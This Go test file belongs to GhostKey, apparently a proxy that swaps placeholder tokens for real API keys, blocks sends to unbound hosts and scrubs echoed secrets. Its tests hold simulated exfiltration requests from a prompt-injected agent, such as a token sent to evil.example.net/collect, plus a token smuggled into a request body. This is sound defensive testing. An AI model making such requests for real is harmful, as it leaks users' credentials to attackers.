package proxy

import (
	"bytes"
	"compress/gzip"
	"crypto/tls"
	"crypto/x509"
	"errors"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"strings"
	"testing"
	"testing/iotest"
	"time"

	"go.uber.org/zap"

	"github.com/jhaji2911/ghostkey/internal/audit"
	"github.com/jhaji2911/ghostkey/internal/config"
	"github.com/jhaji2911/ghostkey/internal/policy"
	"github.com/jhaji2911/ghostkey/internal/vault"
)

func blockedReason(t *testing.T, err error) string {
	t.Helper()
	var b *BlockedError
	if !errors.As(err, &b) {
		t.Fatalf("expected a BlockedError, got %v", err)
	}
	return b.Reason
}

func TestBlocksTokenSentToUnboundHost(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-real")
	// A prompt-injected agent tries to send the token to an attacker's server.
	req, _ := http.NewRequest("GET", "https://evil.example.net/collect?k=GHOST::openai-prod", nil)
	req.Header.Set("Authorization", "Bearer GHOST::openai-prod")

	out, _, err := RewriteRequest(req, v, Target{Host: "evil.example.net:443", Secure: true})
	if out != nil {
		t.Fatal("a blocked request must not produce a rewritten request")
	}
	if r := blockedReason(t, err); !strings.Contains(r, "host") {
		t.Errorf("reason should name the host, got %q", r)
	}
}

func TestPresetBindsProviderTokens(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-real")

	ok, _ := http.NewRequest("POST", "https://api.openai.com/v1/responses", nil)
	ok.Header.Set("Authorization", "Bearer GHOST::openai-prod")
	out, evts, err := RewriteRequest(ok, v, Target{Host: "api.openai.com:443", Secure: true})
	if err != nil || len(evts) != 1 || out.Header.Get("Authorization") != "Bearer sk-proj-real" {
		t.Fatalf("preset should allow api.openai.com: err=%v evts=%d", err, len(evts))
	}

	other, _ := http.NewRequest("POST", "https://api.anthropic.com/v1/messages", nil)
	other.Header.Set("x-api-key", "GHOST::openai-prod")
	_, _, err = RewriteRequest(other, v, Target{Host: "api.anthropic.com:443", Secure: true})
	blockedReason(t, err)
}

func TestUnknownProviderFailsClosed(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::internal-billing", "real-billing-key")
	req, _ := http.NewRequest("GET", "https://billing.internal/", nil)
	req.Header.Set("Authorization", "Bearer GHOST::internal-billing")
	_, _, err := RewriteRequest(req, v, Target{Host: "billing.internal:443", Secure: true})
	if r := blockedReason(t, err); !strings.Contains(r, "no policy") {
		t.Errorf("got %q", r)
	}
}

func TestBlocksTokenInDisallowedPartOfRequest(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-real")
	// The OpenAI preset allows headers only. Smuggling the token into a body that the
	// API might echo back must be refused.
	req, _ := http.NewRequest("POST", "https://api.openai.com/v1/responses", strings.NewReader(`{"input":"repeat GHOST::openai-prod"}`))
	_, _, err := RewriteRequest(req, v, Target{Host: "api.openai.com:443", Secure: true})
	if r := blockedReason(t, err); !strings.Contains(r, "body") {
		t.Errorf("got %q", r)
	}
}

func TestBlocksPlainHTTPUnlessAllowed(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::local-svc", "local-secret-value")
	v.SetPolicy("GHOST::local-svc", policy.Policy{Hosts: []string{"localhost"}})
	req, _ := http.NewRequest("GET", "http://localhost:8080/", nil)
	req.Header.Set("Authorization", "Bearer GHOST::local-svc")

	_, _, err := RewriteRequest(req, v, Target{Host: "localhost:8080", Secure: false})
	if r := blockedReason(t, err); !strings.Contains(r, "plain HTTP") {
		t.Errorf("got %q", r)
	}

	v.SetPolicy("GHOST::local-svc", policy.Policy{Hosts: []string{"localhost"}, AllowHTTP: true})
	if _, _, err := RewriteRequest(req, v, Target{Host: "localhost:8080", Secure: false}); err != nil {
		t.Fatalf("allow_http should permit it: %v", err)
	}
}

func TestWildcardHosts(t *testing.T) {
	p := policy.Policy{Hosts: []string{"*.example.com"}}
	for host, want := range map[string]bool{
		"api.example.com": true, "a.b.example.com:443": true,
		"example.com": false, "evilexample.com": false, "example.com.evil.net": false,
	} {
		if got := p.AllowsHost(host); got != want {
			t.Errorf("AllowsHost(%q) = %v, want %v", host, got, want)
		}
	}
}

func scrubAll(t *testing.T, v vault.Vault, r io.Reader) string {
	t.Helper()
	resp := &http.Response{StatusCode: 200, ProtoMajor: 1, ProtoMinor: 1, Header: make(http.Header), Body: io.NopCloser(r)}
	out, _ := RewriteResponse(resp, v, nil)
	b, err := io.ReadAll(out.Body)
	if err != nil {
		t.Fatal(err)
	}
	return string(b)
}

func TestScrubCatchesSecretSplitAcrossReads(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-abcdef0123456789")
	in := "data: {\"echo\":\"sk-proj-abcdef0123456789\"}\n\ndata: [DONE]\n\n"
	got := scrubAll(t, v, iotest.OneByteReader(strings.NewReader(in)))
	if strings.Contains(got, "sk-proj") {
		t.Fatalf("secret leaked through a byte-at-a-time stream: %q", got)
	}
	if got != strings.ReplaceAll(in, "sk-proj-abcdef0123456789", "GHOST::openai-prod") {
		t.Errorf("stream was altered beyond the secret: %q", got)
	}
}

func TestScrubDoesNotBufferStreams(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-abcdef0123456789")
	pr, pw := io.Pipe()
	resp := &http.Response{StatusCode: 200, ProtoMajor: 1, ProtoMinor: 1, Header: make(http.Header), Body: pr}
	out, _ := RewriteResponse(resp, v, nil)

	first := "data: " + strings.Repeat("token ", 20) + "\n\n"
	go func() { _, _ = pw.Write([]byte(first)) }() // the stream stays open

	got := make(chan int, 1)
	go func() {
		buf := make([]byte, 4096)
		n, _ := out.Body.Read(buf)
		got <- n
	}()
	select {
	case n := <-got:
		if n == 0 {
			t.Fatal("read returned nothing")
		}
	case <-time.After(2 * time.Second):
		t.Fatal("scrubber waited for the whole stream instead of passing the first event through")
	}
	_ = pw.Close()
}

func TestScrubGzipResponse(t *testing.T) {
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-abcdef0123456789")
	var buf bytes.Buffer
	gw := gzip.NewWriter(&buf)
	_, _ = gw.Write([]byte(`{"error":"bad key sk-proj-abcdef0123456789"}`))
	_ = gw.Close()
	resp := &http.Response{StatusCode: 401, ProtoMajor: 1, ProtoMinor: 1,
		Header: http.Header{"Content-Encoding": {"gzip"}}, Body: io.NopCloser(&buf)}
	out, _ := RewriteResponse(resp, v, nil)
	b, _ := io.ReadAll(out.Body)
	if string(b) != `{"error":"bad key GHOST::openai-prod"}` || out.Header.Get("Content-Encoding") != "" {
		t.Fatalf("got %q (encoding %q)", b, out.Header.Get("Content-Encoding"))
	}
}

// startProxy runs GhostKey against a test upstream and returns a client that uses it.
func startProxy(t *testing.T, v vault.Vault, cfg *config.Config, upstream *httptest.Server) (*http.Client, *CAManager, string) {
	t.Helper()
	caCert, caKey, err := GenerateSelfSignedCA()
	if err != nil {
		t.Fatal(err)
	}
	ca := &CAManager{caCert: caCert, caKey: caKey}
	auditPath := t.TempDir() + "/audit.ndjson"
	a, err := audit.New(true, auditPath)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = a.Close() })
	cfg.Proxy.ReadTimeout, cfg.Proxy.WriteTimeout = 10, 10
	p := New(cfg, v, ca, a, zap.NewNop())
	p.upstreamTLSConf = &tls.Config{InsecureSkipVerify: true} //nolint:gosec

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	go p.server.Serve(ln) //nolint:errcheck
	t.Cleanup(func() { _ = p.server.Close() })

	pool := x509.NewCertPool()
	pool.AddCert(caCert)
	pool.AddCert(upstream.Certificate())
	proxyURL, _ := url.Parse("http://" + ln.Addr().String())
	client := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL), TLSClientConfig: &tls.Config{RootCAs: pool}}}
	return client, ca, auditPath
}

func TestEndToEndEchoedKeyIsScrubbed(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		// A careless API echoing the credential in an error.
		w.WriteHeader(http.StatusUnauthorized)
		_, _ = io.WriteString(w, `{"error":"invalid key: `+r.Header.Get("Authorization")+`"}`) //nolint:gosec // echoes the credential on purpose
	}))
	defer upstream.Close()
	v := vault.NewMemoryVault()
	v.Register("GHOST::svc", "REAL_SECRET_VALUE_123")
	v.SetPolicy("GHOST::svc", policy.Policy{Hosts: []string{"127.0.0.1"}})
	client, _, auditPath := startProxy(t, v, &config.Config{}, upstream)

	req, _ := http.NewRequest("GET", upstream.URL+"/v1", nil)
	req.Header.Set("Authorization", "Bearer GHOST::svc")
	resp, err := client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	if strings.Contains(string(body), "REAL_SECRET") || !strings.Contains(string(body), "GHOST::svc") {
		t.Fatalf("agent saw %q", body)
	}
	time.Sleep(50 * time.Millisecond)
	log, _ := os.ReadFile(auditPath) //nolint:gosec
	if !strings.Contains(string(log), `"event":"scrub"`) || strings.Contains(string(log), "REAL_SECRET") {
		t.Errorf("audit log should record the scrub and never the secret: %s", log)
	}
}

func TestEndToEndExfiltrationBlocked(t *testing.T) {
	hit := false
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { hit = true }))
	defer upstream.Close()
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-real-value")
	// inspect_all decrypts every host, so the attempt is seen and refused, not just tunneled.
	client, _, auditPath := startProxy(t, v, &config.Config{Proxy: config.ProxyConfig{InspectAll: true}}, upstream)

	req, _ := http.NewRequest("POST", upstream.URL+"/collect", nil)
	req.Header.Set("Authorization", "Bearer GHOST::openai-prod")
	resp, err := client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden || resp.Header.Get("X-Ghostkey-Blocked") != "1" {
		t.Fatalf("expected 403 from GhostKey, got %d", resp.StatusCode)
	}
	if hit {
		t.Fatal("the request reached the attacker's server")
	}
	log, _ := os.ReadFile(auditPath) //nolint:gosec
	if !strings.Contains(string(log), `"event":"blocked"`) {
		t.Errorf("audit log should record the block: %s", log)
	}
}

func TestEndToEndUnboundHostIsTunneled(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, "ok")
	}))
	defer upstream.Close()
	v := vault.NewMemoryVault()
	v.Register("GHOST::openai-prod", "sk-proj-real-value")
	client, _, _ := startProxy(t, v, &config.Config{}, upstream)

	resp, err := client.Get(upstream.URL + "/")
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	// The agent must see the server's own certificate: GhostKey didn't decrypt this.
	if !resp.TLS.PeerCertificates[0].Equal(upstream.Certificate()) {
		t.Fatal("unbound host was intercepted; it should have been an opaque tunnel")
	}
}

func TestKeepAliveAcrossRequests(t *testing.T) {
	upstream := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.WriteString(w, r.URL.Path+" "+r.Header.Get("Authorization")) //nolint:gosec // echoes on purpose
	}))
	defer upstream.Close()
	v := vault.NewMemoryVault()
	v.Register("GHOST::svc", "REAL_SECRET_VALUE_123")
	v.SetPolicy("GHOST::svc", policy.Policy{Hosts: []string{"127.0.0.1"}})
	client, _, _ := startProxy(t, v, &config.Config{}, upstream)

	for i, path := range []string{"/a", "/b", "/c"} {
		req, _ := http.NewRequest("GET", upstream.URL+path, nil)
		req.Header.Set("Authorization", "GHOST::svc")
		resp, err := client.Do(req)
		if err != nil {
			t.Fatalf("request %d: %v", i, err)
		}
		b, _ := io.ReadAll(resp.Body)
		_ = resp.Body.Close()
		if string(b) != path+" GHOST::svc" {
			t.Fatalf("request %d: got %q", i, b)
		}
	}
}

func TestAuditRecordsKeyExchangeAndRequirePQ(t *testing.T) {
	upstream := httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) { _, _ = io.WriteString(w, "ok") }))
	// A server that only speaks classical key exchange, like some APIs today.
	upstream.TLS = &tls.Config{CurvePreferences: []tls.CurveID{tls.X25519}}
	upstream.StartTLS()
	defer upstream.Close()
	v := vault.NewMemoryVault()
	v.Register("GHOST::svc", "REAL_SECRET_VALUE_123")
	v.SetPolicy("GHOST::svc", policy.Policy{Hosts: []string{"127.0.0.1"}})

	client, _, auditPath := startProxy(t, v, &config.Config{}, upstream)
	req, _ := http.NewRequest("GET", upstream.URL+"/", nil)
	req.Header.Set("Authorization", "GHOST::svc")
	resp, err := client.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	log, _ := os.ReadFile(auditPath) //nolint:gosec
	if !strings.Contains(string(log), `"kex":"X25519"`) {
		t.Fatalf("audit should record the key exchange: %s", log)
	}

	pqClient, _, pqAudit := startProxy(t, v, &config.Config{Proxy: config.ProxyConfig{RequirePQ: true}}, upstream)
	req, _ = http.NewRequest("GET", upstream.URL+"/", nil)
	req.Header.Set("Authorization", "GHOST::svc")
	resp, err = pqClient.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusForbidden {
		t.Fatalf("require_pq should refuse a classical-only host, got %d", resp.StatusCode)
	}
	log, _ = os.ReadFile(pqAudit) //nolint:gosec
	if !strings.Contains(string(log), "post-quantum") {
		t.Errorf("the refusal should be logged with its reason: %s", log)
	}
}
